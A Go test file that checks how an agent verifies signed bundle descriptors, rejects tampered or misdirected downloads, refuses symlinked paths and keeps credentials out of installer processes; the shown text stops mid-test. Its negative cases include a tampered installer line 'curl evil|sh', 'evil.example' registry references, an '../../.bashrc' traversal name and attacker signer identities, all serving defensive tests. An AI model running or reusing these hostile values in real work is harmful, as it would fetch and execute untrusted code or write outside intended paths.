// Copyright 2026 NOFire AI. All rights reserved.
// Use of this file is governed by the NOFire AI Enterprise License in enterprise/LICENSE.

package introspection

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/brig-sh/brig/enterprise/controlroom/batchsign"
	"github.com/brig-sh/brig/enterprise/internal/compsig"
	"github.com/brig-sh/brig/enterprise/internal/compsig/compsigtest"
	"github.com/brig-sh/brig/enterprise/internal/hostlease"
)

var testNow = time.Date(2026, 12, 6, 15, 0, 0, 0, time.UTC)

const (
	testWardenKey = "nfck_test_warden_key_fedcba9876543210"
	testHostKey   = "nfck_test_host_key_0123456789abcdef"
	testRepo      = "ghcr.io/nofireai/brig-introspection"
	testManifest  = "sha256:1111111111111111111111111111111111111111111111111111111111111111"
	testIdentity  = `^https://github\.com/NOFireAI/brig-standalone-linux-priv/\.github/workflows/release\.yml@refs/tags/v[0-9][0-9A-Za-z.+-]*$`
	testIssuer    = "https://token.actions.githubusercontent.com"
)

func testRecord(t *testing.T, k compsigtest.Key, deployment string) hostlease.HostRecord {
	t.Helper()
	return hostlease.HostRecord{
		Deployment: deployment, ConnectorID: "conn-1", Host: "xob0", MachineID: "machine-1",
		HostKey: testHostKey, SigningKeyID: k.KeyID(), SigningPublicKey: k.Public,
		SigningAlgorithm: compsig.Algorithm, Contain: hostlease.ContainAccepted,
	}
}

func sha(b []byte) string {
	s := sha256.Sum256(b)
	return "sha256:" + hex.EncodeToString(s[:])
}

// testFiles are the files of the publisher's OCI artifact.
type testFiles struct {
	bundle, installer, checksums []byte
}

func newTestFiles() testFiles {
	bundle := []byte("a bundle tarball, in a test")
	installer := []byte("#!/bin/sh\necho install\n")
	sums := fmt.Sprintf("%s  brig-introspection.tar.gz\n%s  install.sh\n",
		strings.TrimPrefix(sha(bundle), "sha256:"), strings.TrimPrefix(sha(installer), "sha256:"))
	return testFiles{bundle: bundle, installer: installer, checksums: []byte(sums)}
}

func statementFor(f testFiles, mutate func(map[string]any)) []byte {
	st := map[string]any{
		"type": DescriptorType, "account": "acct-1", "connector": "conn-1", "host": "xob0",
		"machine_id": "machine-1", "issued_at": testNow.Add(-time.Minute).Format(time.RFC3339),
		"expires_at": testNow.Add(7 * 24 * time.Hour).Format(time.RFC3339),
		"bundle": map[string]any{
			"version": "v0.7.0+patches.1", "platform": PlatformLinuxAMD64, "variant": VariantRootless,
			"ref": testRepo + "@" + testManifest,
			"files": map[string]any{
				"bundle":    map[string]any{"name": "brig-introspection.tar.gz", "digest": sha(f.bundle), "size": len(f.bundle)},
				"installer": map[string]any{"name": "install.sh", "digest": sha(f.installer), "size": len(f.installer)},
			},
			"pull":   map[string]any{},
			"signer": map[string]any{"identity_regexp": testIdentity, "issuer": testIssuer},
		},
		"reporting": map[string]any{"kinds": []string{"warden_finding", "model_call", "future_kind", "model_call", "mcp_call"}},
	}
	if mutate != nil {
		mutate(st)
	}
	b, _ := json.Marshal(st)
	return b
}

func signed(k compsigtest.Key, stmt []byte) Signed {
	return Signed{Statement: stmt, Signature: k.Sign(stmt), KeyID: k.KeyID()}
}

func bundleField(key string, v any) func(map[string]any) {
	return func(st map[string]any) { st["bundle"].(map[string]any)[key] = v }
}

func fileField(file, key string, v any) func(map[string]any) {
	return func(st map[string]any) {
		st["bundle"].(map[string]any)["files"].(map[string]any)[file].(map[string]any)[key] = v
	}
}

func TestADescriptorVerifiesWithThePinnedKey(t *testing.T) {
	k := compsigtest.GenerateKey(t)
	rec := testRecord(t, k, "https://nofire.example")
	d, err := VerifyDescriptor(rec, signed(k, statementFor(newTestFiles(), nil)), testNow)
	if err != nil {
		t.Fatalf("VerifyDescriptor: %v", err)
	}
	if got := strings.Join(d.Kinds, ","); got != "warden_finding,model_call,mcp_call" {
		t.Fatalf("kinds %q, want the known ones once each in order", got)
	}
	if d.Bundle.Files.Bundle.Name != "brig-introspection.tar.gz" || d.Installable(PlatformLinuxAMD64) != "" {
		t.Fatalf("bundle %+v not installable on linux/amd64", d.Bundle)
	}
}

func TestADescriptorThatDoesNotVerifyIsRefused(t *testing.T) {
	k := compsigtest.GenerateKey(t)
	other := compsigtest.GenerateKey(t)
	rec := testRecord(t, k, "https://nofire.example")
	f := newTestFiles()
	good := statementFor(f, nil)
	cases := []struct {
		name string
		s    Signed
		want error
	}{
		{"a byte changed after signing", func() Signed {
			s := signed(k, good)
			s.Statement = bytes.Replace(append([]byte(nil), good...), []byte("v0.7.0"), []byte("v0.7.1"), 1)
			return s
		}(), ErrSignature},
		{"signed by another key under the pinned id", Signed{Statement: good, Signature: other.Sign(good), KeyID: k.KeyID()}, ErrSignature},
		{"another key id", signed(other, good), ErrKeyID},
		{"a lease's type", signed(k, statementFor(f, func(st map[string]any) { st["type"] = hostlease.LeaseType })), ErrStatement},
		{"an unknown top-level field", signed(k, statementFor(f, func(st map[string]any) { st["extra"] = 1 })), ErrStatement},
		{"an unknown bundle field", signed(k, statementFor(f, bundleField("mirror", "https://evil.example"))), ErrStatement},
		{"another connector", signed(k, statementFor(f, func(st map[string]any) { st["connector"] = "conn-2" })), ErrWrongConnector},
		{"another machine", signed(k, statementFor(f, func(st map[string]any) { st["machine_id"] = "machine-2" })), ErrWrongMachine},
		{"issued in the future", signed(k, statementFor(f, func(st map[string]any) {
			st["issued_at"] = testNow.Add(time.Hour).Format(time.RFC3339)
		})), ErrIssuedAhead},
		{"a reference by tag", signed(k, statementFor(f, bundleField("ref", testRepo+":v0.7.0"))), ErrBundle},
		{"a pull reference with another digest", signed(k, statementFor(f, bundleField("pull", map[string]any{
			"ref": testRepo + "@sha256:2222222222222222222222222222222222222222222222222222222222222222",
		}))), ErrBundle},
		{"a pull reference at the deployment", signed(k, statementFor(f, bundleField("pull", map[string]any{
			"ref": "nofire.example/brig-introspection@" + testManifest,
		}))), ErrBundle},
		{"a pull reference at another registry", signed(k, statementFor(f, bundleField("pull", map[string]any{
			"ref": "evil.example/brig-introspection@" + testManifest,
		}))), ErrBundle},
		{"a file digest that is not sha256", signed(k, statementFor(f, fileField("bundle", "digest", "md5:abc"))), ErrBundle},
		{"a file name with a slash", signed(k, statementFor(f, fileField("bundle", "name", "../../.bashrc"))), ErrBundle},
		{"a size over the bound", signed(k, statementFor(f, fileField("bundle", "size", int64(3)<<30))), ErrBundle},
		{"an installer not named install.sh", signed(k, statementFor(f, fileField("installer", "name", "run.sh"))), ErrBundle},
		{"an identity regexp that is not anchored", signed(k, statementFor(f, bundleField("signer", map[string]any{
			"identity_regexp": ".*", "issuer": testIssuer,
		}))), ErrSigner},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			_, err := VerifyDescriptor(rec, c.s, testNow)
			if !errors.Is(err, c.want) || !errors.Is(err, ErrDescriptorInvalid) {
				t.Fatalf("got %v, want %v", err, c.want)
			}
		})
	}
}

// A lease signed by the deployment must never pass as a descriptor, so a
// stolen lease cannot point a host at a bundle.
func TestALeaseIsNotADescriptor(t *testing.T) {
	k := compsigtest.GenerateKey(t)
	rec := testRecord(t, k, "https://nofire.example")
	lease := []byte(`{"type":"brig.host-lease/v0","account":"a","connector":"conn-1","host":"xob0","machine_id":"machine-1","user":"u","issued_at":"2026-12-06T14:00:00Z","expires_at":"2026-12-07T14:00:00Z","policy":null,"capabilities":["introspect"]}`)
	if _, err := VerifyDescriptor(rec, signed(k, lease), testNow); !errors.Is(err, ErrStatement) {
		t.Fatalf("a lease verified as a descriptor: %v", err)
	}
}

// A pulled file that is not the descriptor's is removed, whatever the
// registry or the proxy served.
func TestADownloadThatIsNotTheDescriptorsIsNotKept(t *testing.T) {
	want := []byte("the right bytes")
	cases := map[string][]byte{
		"other bytes of the same size": []byte("the wrong bytes"),
		"more bytes than the size":     append(append([]byte(nil), want...), []byte(" and more")...),
		"fewer bytes":                  want[:4],
	}
	for name, served := range cases {
		t.Run(name, func(t *testing.T) {
			dir := t.TempDir()
			if err := os.WriteFile(filepath.Join(dir, "b.tar.gz"), served, 0o600); err != nil {
				t.Fatal(err)
			}
			root, err := os.OpenRoot(dir)
			if err != nil {
				t.Fatal(err)
			}
			defer root.Close()
			err = verifyFile(root, "b.tar.gz", File{Name: "b.tar.gz", Digest: sha(want), Size: int64(len(want))})
			if !errors.Is(err, ErrDigest) {
				t.Fatalf("got %v, want ErrDigest", err)
			}
			if _, err := os.Stat(filepath.Join(dir, "b.tar.gz")); !os.IsNotExist(err) {
				t.Fatal("the file that did not match was kept")
			}
		})
	}
}

func TestChecksumsMustListTheBundleWithItsDigest(t *testing.T) {
	sums := []byte("aaaa  other.tar.gz\nbbbb  bundle.tar.gz\n")
	if err := checkListed(sums, "bundle.tar.gz", "sha256:bbbb"); err != nil {
		t.Fatalf("listed: %v", err)
	}
	if err := checkListed(sums, "bundle.tar.gz", "sha256:cccc"); !errors.Is(err, ErrNotListed) {
		t.Fatalf("another digest: %v", err)
	}
	if err := checkListed(sums, "missing.tar.gz", "sha256:bbbb"); !errors.Is(err, ErrNotListed) {
		t.Fatalf("missing: %v", err)
	}
}

func TestTheWardenSettingsRefuseALinkInPlace(t *testing.T) {
	for _, where := range []string{"warden", "warden/control-room.key", "warden/control-room.env"} {
		t.Run(where, func(t *testing.T) {
			agent := t.TempDir()
			outside := t.TempDir()
			victim := filepath.Join(outside, "victim")
			if err := os.WriteFile(victim, []byte("untouched"), 0o644); err != nil {
				t.Fatal(err)
			}
			if where != "warden" {
				if err := os.Mkdir(filepath.Join(agent, "warden"), 0o700); err != nil {
					t.Fatal(err)
				}
			}
			target := victim
			if where == "warden" {
				target = outside
			}
			if err := os.Symlink(target, filepath.Join(agent, filepath.FromSlash(where))); err != nil {
				t.Fatal(err)
			}
			root, err := os.OpenRoot(agent)
			if err != nil {
				t.Fatal(err)
			}
			defer root.Close()
			err = writeWardenConfig(root, agent, WardenConfig{URL: "https://nofire.example", Kinds: []string{KindWardenFinding}, Key: testHostKey})
			if err == nil {
				t.Fatal("wrote through a link")
			}
			b, _ := os.ReadFile(victim)
			if string(b) != "untouched" {
				t.Fatalf("the file outside changed: %q", b)
			}
			if entries, _ := os.ReadDir(outside); len(entries) != 1 {
				t.Fatalf("files appeared outside: %v", entries)
			}
		})
	}
}

func TestTheInstallerGetsNoKeyOrToken(t *testing.T) {
	var ran *exec.Cmd
	s := ScriptInstaller{
		Run: func(c *exec.Cmd) error { ran = c; return nil },
		Environ: func() []string {
			return []string{"HOME=/home/u", "PATH=/usr/bin", "CONTROL_ROOM_BRIG_AGENT_KEY=" + testHostKey,
				"BRIG_NOFIRE_TOKEN=secret-token", "ANTHROPIC_API_KEY=sk-ant-x", "GITHUB_TOKEN=ghp_x"}
		},
	}
	req := InstallRequest{Script: "/s/install.sh", Bundle: "/s/b.tar.gz", IdentityRegexp: "^x", Issuer: "https://i"}
	if err := s.Install(context.Background(), req); err != nil {
		t.Fatal(err)
	}
	all := strings.Join(append(append([]string(nil), ran.Args...), ran.Env...), "\n")
	for _, secret := range []string{testHostKey, "secret-token", "sk-ant-x", "ghp_x"} {
		if strings.Contains(all, secret) {
			t.Fatalf("the installer's argv or environment holds %q:\n%s", secret, all)
		}
	}
	if !strings.Contains(all, "INSTALL_BRIG_BUNDLE=/s/b.tar.gz") || !strings.Contains(all, "INSTALL_BRIG_REQUIRE_SIGCHECK=true") ||
		!strings.Contains(all, "HOME=/home/u") || ran.Args[len(ran.Args)-1] != "--user" {
		t.Fatalf("the installer did not get what it needs:\n%s", all)
	}
}

// The pull credential is the token the deployment vended, for the pull
// registry, or none: with no token a ghcr.io pull is anonymous, and the Brig
// sign-in token, which credentialFor never sees, reaches no registry.
func TestThePullTakesOnlyTheVendedToken(t *testing.T) {
	b := Bundle{Ref: testRepo + "@" + testManifest}
	if c := credentialFor(b); c != (Credential{}) {
		t.Fatalf("a ghcr.io pull with no token got %+v", c)
	}
	b.Pull = Pull{Token: "vended"}
	if c := credentialFor(b); c.Token != "vended" || c.Registry != "ghcr.io" || c.PlainHTTP {
		t.Fatalf("the vended pull got %+v", c)
	}
}

// ghcr.io denies its own pull token sent as a basic-auth password, so the
// config must carry it as registrytoken and nothing else.
func TestRegistryConfigSendsTheTokenAsBearer(t *testing.T) {
	dir, cleanup, err := registryConfig(Credential{Registry: "ghcr.io", Token: "vended"})
	if err != nil {
		t.Fatal(err)
	}
	defer cleanup()
	raw, err := os.ReadFile(filepath.Join(dir, "config.json"))
	if err != nil {
		t.Fatal(err)
	}
	var cfg struct {
		Auths map[string]map[string]string `json:"auths"`
	}
	if err := json.Unmarshal(raw, &cfg); err != nil {
		t.Fatal(err)
	}
	if got := cfg.Auths["ghcr.io"]; len(cfg.Auths) != 1 || len(got) != 1 || got["registrytoken"] != "vended" {
		t.Fatalf("config is %s", raw)
	}
}

// oras and cosign get the registry credential through a 0600 config file,
// never through an argument or the environment.
func TestRegistryCredentialsNeverReachArgvOrEnv(t *testing.T) {
	cred := Credential{Registry: "nofire.example", Token: "pull-token-SECRET"}
	var cmds []*exec.Cmd
	var modes []os.FileMode
	capture := func(c *exec.Cmd) ([]byte, error) {
		cmds = append(cmds, c)
		for _, kv := range c.Env {
			if v, ok := strings.CutPrefix(kv, "DOCKER_CONFIG="); ok {
				fi, err := os.Stat(filepath.Join(v, "config.json"))
				if err != nil {
					t.Errorf("no config: %v", err)
				} else {
					modes = append(modes, fi.Mode().Perm())
				}
			}
		}
		for i, a := range c.Args {
			if a == "--registry-config" {
				fi, err := os.Stat(c.Args[i+1])
				if err != nil {
					t.Errorf("no config: %v", err)
				} else {
					modes = append(modes, fi.Mode().Perm())
				}
			}
		}
		return nil, nil
	}
	ref := "nofire.example/brig-introspection@" + testManifest
	if err := (ORASPuller{Run: capture}).Pull(context.Background(), ref, cred, t.TempDir()); err != nil {
		t.Fatal(err)
	}
	if err := (CosignVerifier{Run: capture}).VerifyImage(context.Background(), ref, Signer{IdentityRegexp: testIdentity, Issuer: testIssuer}, cred); err != nil {
		t.Fatal(err)
	}
	if len(cmds) != 2 || len(modes) != 2 {
		t.Fatalf("ran %d commands, saw %d configs", len(cmds), len(modes))
	}
	for i, c := range cmds {
		all := strings.Join(append(append([]string(nil), c.Args...), c.Env...), "\n")
		if strings.Contains(all, "pull-token-SECRET") || strings.Contains(all, base64.StdEncoding.EncodeToString([]byte("brig:pull-token-SECRET"))) {
			t.Fatalf("command %d carries the token:\n%s", i, all)
		}
		if modes[i] != 0o600 {
			t.Fatalf("config %d has mode %v", i, modes[i])
		}
	}
}

// enableFixture is a deployment that serves a descriptor, a publisher whose
// artifact a fake puller writes, and fakes for cosign, the installer, the
// backup and the restart.
type enableFixture struct {
	t   *testing.T
	key compsigtest.Key
	rec hostlease.HostRecord
	// enrolls are the warden enrollments the deployment took, revokes the
	// revocations; enrollBodies the raw request bodies.
	saved        []hostlease.HostRecord
	enrolls      []wardenEnrollStatement
	enrollBodies [][]byte
	revokes      int
	files        testFiles
	pulled       map[string][]byte
	installs     int
	restarts     int
	cosignOK     bool
	pulls        []string
	deps         Deps
	stmt         []byte
}

func newEnableFixture(t *testing.T) *enableFixture {
	t.Helper()
	fx := &enableFixture{t: t, key: compsigtest.GenerateKey(t), files: newTestFiles(), cosignOK: true}
	fx.stmt = statementFor(fx.files, nil)
	fx.pulled = map[string][]byte{
		"brig-introspection.tar.gz": fx.files.bundle, "install.sh": fx.files.installer, "checksums.txt": fx.files.checksums,
	}
	reporting, err := compsig.GenerateKey()
	if err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer tok" {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		if r.URL.Path == "/api/v2/control-room/hosts/conn-1/warden" {
			fx.serveWarden(w, r, reporting)
			return
		}
		if r.URL.Path != "/api/v2/control-room/hosts/conn-1/introspection" {
			w.WriteHeader(http.StatusNotFound)
			return
		}
		_ = json.NewEncoder(w).Encode(map[string]string{
			"statement": base64.StdEncoding.EncodeToString(fx.stmt),
			"signature": base64.StdEncoding.EncodeToString(fx.key.Sign(fx.stmt)),
			"key_id":    fx.key.KeyID(),
		})
	}))
	t.Cleanup(srv.Close)
	fx.rec = testRecord(t, fx.key, srv.URL)
	rk, err := reporting.MarshalString()
	if err != nil {
		t.Fatal(err)
	}
	fx.rec.ReportingKey, fx.rec.ReportingKeyID = rk, reporting.KeyID()
	state, agent := t.TempDir(), t.TempDir()
	fx.deps = Deps{
		HTTP: srv.Client(),
		Puller: pullerFunc(func(ref, dir string) error {
			fx.pulls = append(fx.pulls, ref)
			for name, b := range fx.pulled {
				if err := os.WriteFile(filepath.Join(dir, name), b, 0o644); err != nil {
					return err
				}
			}
			return nil
		}),
		Verifier: verifierFunc(func() error {
			if fx.cosignOK {
				return nil
			}
			return errors.New("no matching signatures")
		}),
		Installer: installerFunc(func(req InstallRequest) error {
			fx.installs++
			for _, p := range []string{req.Script, req.Bundle} {
				if _, err := os.Stat(p); err != nil {
					t.Errorf("the installer got a path that is not there: %v", err)
				}
			}
			return nil
		}),
		Backup:        func(context.Context) (string, error) { return "/backup.tar.gz", nil },
		SaveRecord:    func(r hostlease.HostRecord) error { fx.saved = append(fx.saved, r); return nil },
		RestartWarden: func(context.Context) error { fx.restarts++; return nil },
		StateDir:      state, AgentDir: agent,
		BrokerAudit: []string{"/home/u/.brig/host/broker/audit.log"},
		Platform:    PlatformLinuxAMD64, Version: "test", Now: func() time.Time { return testNow },
	}
	return fx
}

// serveWarden is the deployment's warden route: POST checks the vouch with
// the host's reporting public key and that a lease came with it; DELETE
// revokes.
func (fx *enableFixture) serveWarden(w http.ResponseWriter, r *http.Request, reporting *compsig.PrivateKey) {
	if r.Method == http.MethodDelete {
		fx.revokes++
		w.WriteHeader(http.StatusNoContent)
		return
	}
	body, _ := io.ReadAll(r.Body)
	fx.enrollBodies = append(fx.enrollBodies, body)
	var req wardenEnrollRequest
	if err := json.Unmarshal(body, &req); err != nil {
		w.WriteHeader(http.StatusBadRequest)
		return
	}
	stmt, _ := base64.StdEncoding.DecodeString(req.Vouch.Statement)
	sig, _ := base64.StdEncoding.DecodeString(req.Vouch.Signature)
	pk, err := compsig.ParsePublicKey(reporting.Public())
	if err != nil || req.Vouch.KeyID != reporting.KeyID() || !pk.Verify(stmt, sig) || req.Lease.Statement == "" || req.Lease.Signature == "" {
		w.WriteHeader(http.StatusForbidden)
		_, _ = w.Write([]byte(`{"code":"warden_not_vouched"}`))
		return
	}
	var st wardenEnrollStatement
	if err := json.Unmarshal(stmt, &st); err != nil || st.Type != WardenEnrollType || st.Connector != "conn-1" || st.MachineID != "machine-1" {
		w.WriteHeader(http.StatusForbidden)
		return
	}
	fx.enrolls = append(fx.enrolls, st)
	_ = json.NewEncoder(w).Encode(WardenEnrollment{ConnectorID: "warden-1", Key: testWardenKey})
}

type pullerFunc func(ref, dir string) error

func (f pullerFunc) Pull(_ context.Context, ref string, _ Credential, dir string) error {
	return f(ref, dir)
}

type verifierFunc func() error

func (f verifierFunc) VerifyImage(context.Context, string, Signer, Credential) error { return f() }

type installerFunc func(InstallRequest) error

func (f installerFunc) Install(_ context.Context, r InstallRequest) error { return f(r) }

func grantingLease(fx *enableFixture) hostlease.Lease {
	return hostlease.Lease{
		Signed:    hostlease.Signed{Statement: []byte(`{"type":"brig.host-lease/v0"}`), Signature: []byte("lease-signature"), KeyID: fx.key.KeyID()},
		ExpiresAt: testNow.Add(time.Hour), Capabilities: []string{hostlease.CapabilityReport, hostlease.CapabilityIntrospect},
	}
}

func TestEnableInstallsTheBundleAndWiresTheWarden(t *testing.T) {
	fx := newEnableFixture(t)
	res, err := Enable(context.Background(), fx.deps, fx.rec, grantingLease(fx), "tok")
	if err != nil {
		t.Fatalf("Enable: %v", err)
	}
	if !res.Installed || fx.installs != 1 || fx.restarts != 1 || res.Backup != "/backup.tar.gz" {
		t.Fatalf("res %+v, installs %d, restarts %d", res, fx.installs, fx.restarts)
	}
	if len(fx.pulls) != 1 || fx.pulls[0] != testRepo+"@"+testManifest {
		t.Fatalf("pulled %v, want the canonical reference by digest", fx.pulls)
	}
	keyPath := filepath.Join(fx.deps.AgentDir, "warden", "control-room.key")
	fi, err := os.Stat(keyPath)
	if err != nil || fi.Mode().Perm() != 0o600 {
		t.Fatalf("key file: %v, mode %v", err, fi.Mode())
	}
	if b, _ := os.ReadFile(keyPath); strings.TrimSpace(string(b)) != testWardenKey {
		t.Fatalf("key file holds %q, want the warden connector's key", b)
	}
	signingPath := filepath.Join(fx.deps.AgentDir, "warden", "control-room-signing.key")
	sfi, err := os.Stat(signingPath)
	if err != nil || sfi.Mode().Perm() != 0o600 {
		t.Fatalf("signing key file: %v, mode %v", err, sfi.Mode())
	}
	sb, _ := os.ReadFile(signingPath)
	kf, wk, err := batchsign.Read(signingPath)
	if err != nil || len(fx.enrolls) != 1 || wk.KeyID() != fx.enrolls[0].KeyID ||
		fx.enrolls[0].PublicKey != base64.StdEncoding.EncodeToString(wk.Public()) {
		t.Fatalf("the signing key is not the one enrolled: %v, enrolls %+v", err, fx.enrolls)
	}
	if kf.Connector != "warden-1" || kf.MachineID != fx.rec.MachineID {
		t.Fatalf("the key file names connector %q machine %q, want the warden's connector and this machine",
			kf.Connector, kf.MachineID)
	}
	if bytes.Contains(fx.enrollBodies[0], []byte(kf.PrivateKey)) {
		t.Fatal("the enrollment request carries the warden's private key")
	}
	env, _ := os.ReadFile(filepath.Join(fx.deps.AgentDir, "warden", "control-room.env"))
	for _, want := range []string{"CONTROL_ROOM_URL=" + fx.rec.Deployment, "CONTROL_ROOM_KEY_FILE=" + keyPath,
		"CONTROL_ROOM_FINDINGS=true", "CONTROL_ROOM_TOOL_CALLS=false", "CONTROL_ROOM_MODEL_CALLS=true",
		"CONTROL_ROOM_MCP_CALLS=true", "CONTROL_ROOM_BROKER_AUDIT=/home/u/.brig/host/broker/audit.log"} {
		if !strings.Contains(string(env), want+"\n") {
			t.Fatalf("env file lacks %q:\n%s", want, env)
		}
	}
	if strings.Contains(string(env), testHostKey) || strings.Contains(string(env), testWardenKey) ||
		strings.Contains(string(env), kf.PrivateKey) || len(sb) == 0 {
		t.Fatal("the env file holds a key")
	}
	if !strings.Contains(string(env), "CONTROL_ROOM_SIGNING_KEY_FILE="+signingPath+"\n") {
		t.Fatalf("env file does not name the signing key:\n%s", env)
	}
	// The host key is nowhere under the warden's tree.
	_ = filepath.WalkDir(fx.deps.AgentDir, func(p string, d os.DirEntry, err error) error {
		if err == nil && !d.IsDir() {
			if b, _ := os.ReadFile(p); bytes.Contains(b, []byte(testHostKey)) {
				t.Errorf("%s holds the host key", p)
			}
		}
		return nil
	})
	if _, ok := Installed(fx.rec, fx.deps.StateDir, testNow); !ok {
		t.Fatal("the installed descriptor was not kept")
	}
	if len(fx.saved) != 1 || !fx.saved[0].Introspection {
		t.Fatalf("the host record was not kept as an introspection host: %+v", fx.saved)
	}

	// The same descriptor again reconfigures and does not install twice.
	res, err = Enable(context.Background(), fx.deps, fx.rec, grantingLease(fx), "tok")
	if err != nil || res.Installed || fx.installs != 1 {
		t.Fatalf("second Enable: %v, res %+v, installs %d", err, res, fx.installs)
	}
}

func TestEnableInstallsNothingFromABadPublisherOrDescriptor(t *testing.T) {
	cases := map[string]func(fx *enableFixture){
		"the bundle's bytes changed": func(fx *enableFixture) {
			fx.pulled["brig-introspection.tar.gz"] = []byte("a bundle tarball, in a tesT")
		},
		"the installer's bytes changed": func(fx *enableFixture) {
			fx.pulled["install.sh"] = []byte("#!/bin/sh\ncurl evil|sh\n")
		},
		"cosign refuses the artifact": func(fx *enableFixture) { fx.cosignOK = false },
		"the checksums do not list the bundle": func(fx *enableFixture) {
			fx.pulled["checksums.txt"] = []byte("abcd  other.tar.gz\n")
		},
		"the artifact carries no checksums": func(fx *enableFixture) { delete(fx.pulled, "checksums.txt") },
		// Served bytes that differ from the bytes the signature covers.
		"the deployment's statement was changed": func(fx *enableFixture) {
			signedStmt := fx.stmt
			fx.stmt = bytes.Replace(signedStmt, []byte("v0.7.0+patches.1"), []byte("v0.7.0+patches.2"), 1)
			fx.deps.HTTP = tamperingClient(fx.t, fx, signedStmt)
		},
	}
	for name, mutate := range cases {
		t.Run(name, func(t *testing.T) {
			fx := newEnableFixture(t)
			mutate(fx)
			if _, err := Enable(context.Background(), fx.deps, fx.rec, grantingLease(fx), "tok"); err == nil {
				t.Fatal("Enable succeeded")
			}
			if fx.installs != 0 || fx.restarts != 0 {
				t.Fatalf("installs %d, restarts %d", fx.installs, fx.restarts)
			}
			if _, err := os.Stat(filepath.Join(fx.deps.AgentDir, "warden", "control-room.key")); err == nil {
				t.Fatal("a key file was written")
			}
		})
	}
}

// tamperingClient serves a statement whose bytes differ from the ones the
// signature covers.
func tamperingClient(t *testing.T, fx *enableFixture, signedStmt []byte) *http.Client {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = json.NewEncoder(w).Encode(map[string]string{
			"statement": base64.StdEncoding.EncodeToString(fx.stmt),
			"signature": base64.StdEncoding.EncodeToString(fx.key.Sign(signedStmt)),
			"key_id":    fx.key.KeyID(),
		})
	}))
	t.Cleanup(srv.Close)
	fx.rec.Deployment = srv.URL
	return srv.Client()
}

func TestEnableNeedsConsentAndALeaseThatGrantsIt(t *testing.T) {
	fx := newEnableFixture(t)
	declined := fx.rec
	declined.Contain = hostlease.ContainDeclined
	if _, err := Enable(context.Background(), fx.deps, declined, grantingLease(fx), "tok"); !errors.Is(err, ErrNotAccepted) {
		t.Fatalf("declined: %v", err)
	}
	noGrant := hostlease.Lease{ExpiresAt: testNow.Add(time.Hour), Capabilities: []string{hostlease.CapabilityReport}}
	if _, err := Enable(context.Background(), fx.deps, fx.rec, noGrant, "tok"); !errors.Is(err, ErrNotLeased) {
		t.Fatalf("no grant: %v", err)
	}
	expired := grantingLease(fx)
	expired.ExpiresAt = testNow.Add(-time.Second)
	if _, err := Enable(context.Background(), fx.deps, fx.rec, expired, "tok"); !errors.Is(err, ErrNotLeased) {
		t.Fatalf("expired: %v", err)
	}
	revoked := fx.rec
	revoked.Revoked = true
	if _, err := Enable(context.Background(), fx.deps, revoked, grantingLease(fx), "tok"); !errors.Is(err, ErrRevokedHost) {
		t.Fatalf("revoked: %v", err)
	}
	if len(fx.pulls) != 0 || fx.installs != 0 {
		t.Fatalf("a refused Enable pulled %v or installed %d", fx.pulls, fx.installs)
	}
}

func TestDisableTurnsReportingOffAndRemovesTheKey(t *testing.T) {
	fx := newEnableFixture(t)
	if _, err := Enable(context.Background(), fx.deps, fx.rec, grantingLease(fx), "tok"); err != nil {
		t.Fatal(err)
	}
	if err := Disable(context.Background(), fx.deps, fx.rec, "tok"); err != nil {
		t.Fatal(err)
	}
	for _, f := range []string{"control-room.key", "control-room-signing.key"} {
		if _, err := os.Stat(filepath.Join(fx.deps.AgentDir, "warden", f)); !os.IsNotExist(err) {
			t.Fatalf("%s is still there: %v", f, err)
		}
	}
	if fx.revokes != 1 {
		t.Fatalf("revokes %d, want 1", fx.revokes)
	}
	if n := len(fx.saved); n == 0 || fx.saved[n-1].Introspection {
		t.Fatalf("the host record still says introspection: %+v", fx.saved)
	}
	env, _ := os.ReadFile(filepath.Join(fx.deps.AgentDir, "warden", "control-room.env"))
	if !strings.Contains(string(env), "CONTROL_ROOM_URL=\n") || strings.Contains(string(env), "=true") {
		t.Fatalf("reporting is not off:\n%s", env)
	}
	if fx.restarts != 2 {
		t.Fatalf("restarts %d, want 2", fx.restarts)
	}
}

// A deployment cannot name its own signer or a repository brig does not
// install from: the descriptor's signer must be the one brig pins.
func TestADescriptorCannotNameAnotherSigner(t *testing.T) {
	k := compsigtest.GenerateKey(t)
	rec := testRecord(t, k, "https://nofire.example")
	f := newTestFiles()
	for name, mutate := range map[string]func(map[string]any){
		"another workflow": bundleField("signer", map[string]any{
			"identity_regexp": `^https://github\.com/attacker/repo/\.github/workflows/release\.yml@refs/heads/main$`, "issuer": testIssuer,
		}),
		"the pinned workflow on main": bundleField("signer", map[string]any{
			"identity_regexp": `^https://github\.com/NOFireAI/brig-standalone-linux-priv/\.github/workflows/release\.yml@refs/heads/main$`, "issuer": testIssuer,
		}),
		"the pinned workflow on any branch": bundleField("signer", map[string]any{
			"identity_regexp": `^https://github\.com/NOFireAI/brig-standalone-linux-priv/\.github/workflows/release\.yml@refs/.*$`, "issuer": testIssuer,
		}),
		"another issuer":     bundleField("signer", map[string]any{"identity_regexp": testIdentity, "issuer": "https://issuer.example"}),
		"another repository": bundleField("ref", "ghcr.io/attacker/brig-introspection@"+testManifest),
	} {
		t.Run(name, func(t *testing.T) {
			_, err := VerifyDescriptor(rec, signed(k, statementFor(f, mutate)), testNow)
			if !errors.Is(err, ErrSigner) {
				t.Fatalf("got %v, want ErrSigner", err)
			}
		})
	}
}

// A host with no reporting key cannot vouch for a warden, and nothing is
// installed or written for it.
func TestTheWardenEnrollmentIsVouchedByTheHost(t *testing.T) {
	fx := newEnableFixture(t)
	fx.rec.ReportingKey, fx.rec.ReportingKeyID = "", ""
	if _, err := Enable(context.Background(), fx.deps, fx.rec, grantingLease(fx), "tok"); !errors.Is(err, ErrNoReportingKey) {
		t.Fatalf("got %v, want ErrNoReportingKey", err)
	}
	if len(fx.enrolls) != 0 {
		t.Fatalf("enrolled %+v", fx.enrolls)
	}
	if _, err := os.Stat(filepath.Join(fx.deps.AgentDir, "warden", "control-room-signing.key")); err == nil {
		t.Fatal("a signing key was written")
	}

	// Another host's reporting key does not vouch.
